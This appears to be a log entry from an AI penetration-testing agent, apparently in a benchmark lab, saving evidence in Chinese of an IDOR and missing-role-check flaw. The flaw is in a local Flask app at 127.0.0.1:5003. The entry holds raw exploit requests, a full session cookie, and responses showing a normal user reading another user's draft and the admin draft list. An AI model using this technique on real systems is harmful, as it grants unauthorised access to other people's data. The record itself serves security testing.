# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","artifact_path":"/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261214-131651_pid1459893/aispace/1521_session_20261214_90254/task_plan-task63c3fdc6-32e0-498b-a3f9-d98baad50298_idor_越权验证读取他人与_admin_草稿/tool_calls/2_do_http_request_a7_get_admin_drafts/combined_output.txt","command":"GET /edit_draft/1 ; GET /admin/drafts (普通用户 raideruser01 session)","evidence_content":"IDOR 差异与越权读取（attempt=7 一手报文，攻击者 = 普通账号 raideruser01）。\n\n请求 A（越权读取他人草稿对象）：\nGET /edit_draft/1 HTTP/1.1\nHost: 127.0.0.1:5003\nCookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_2aU7w87yjB-.axTwYw.2VfkHzjeYMYaNU6dw1Ss4_Gc-JA\n响应 A：HTTP/1.1 200 OK / Server: Werkzeug/3.0.6 Python/3.8.17 / Content-Type: text/html; charset=utf-8 / Content-Length: 1869\n正文关键串：form action=/edit_draft/1；`\u003cinput class=\"form-control form-control-lg\" id=\"title\" maxlength=\"100\" minlength=\"1\" name=\"title\" required type=\"text\" value=\"admin_draft\"\u003e`；content textarea 为空。\n→ title=admin_draft 的对象不属于 raideruser01，仅替换整数 ID 即可读取，缺少对象级属主校验。\n\n请求 B（垂直越权读取管理面列表）：\nGET /admin/drafts HTTP/1.1（同一 Cookie）\n响应 B：HTTP/1.1 200 OK / Content-Length: 1370\n正文关键串：`\u003ctitle\u003eadmin's Drafts\u003c/title\u003e`、`\u003ch2\u003eadmin's Drafts\u003c/h2\u003e`、`\u003ch3\u003eadmin_draft\u003c/h3\u003e\u003ca href=\"/edit_draft/1\" class=\"btn btn-primary\"\u003eView and Edit\u003c/a\u003e`\n→ 普通用户直接读取 admin 的草稿列表，路由仅校验登录不校验角色。\n\n对照（同会话历史实测）：自身 GET /edit_draft/2 → 200 / Content-Length: 1970（title=\"raideruser01 baseline draft\"，content=\"Baseline draft created by raideruser01 for IDOR testing. marker=raideruser01-baseline\"）；不存在 GET /edit_draft/99 → 404 / Content-Length: 207。三者构成 200/200/404 的可区分对照，长度差 1970-1869=101 字节。\n\n结论：IDOR（水平/跨主体）与缺失角色校验（垂直）同时成立，原始报文可复现。","evidence_id":"idor_diff_attempt7_1314348001","identifier":"save_idor_diff_attempt7","tool_call_id":"call_00_cfmswj25fyqab3a3guinxj37","tool_name":"do_http_request"}
```

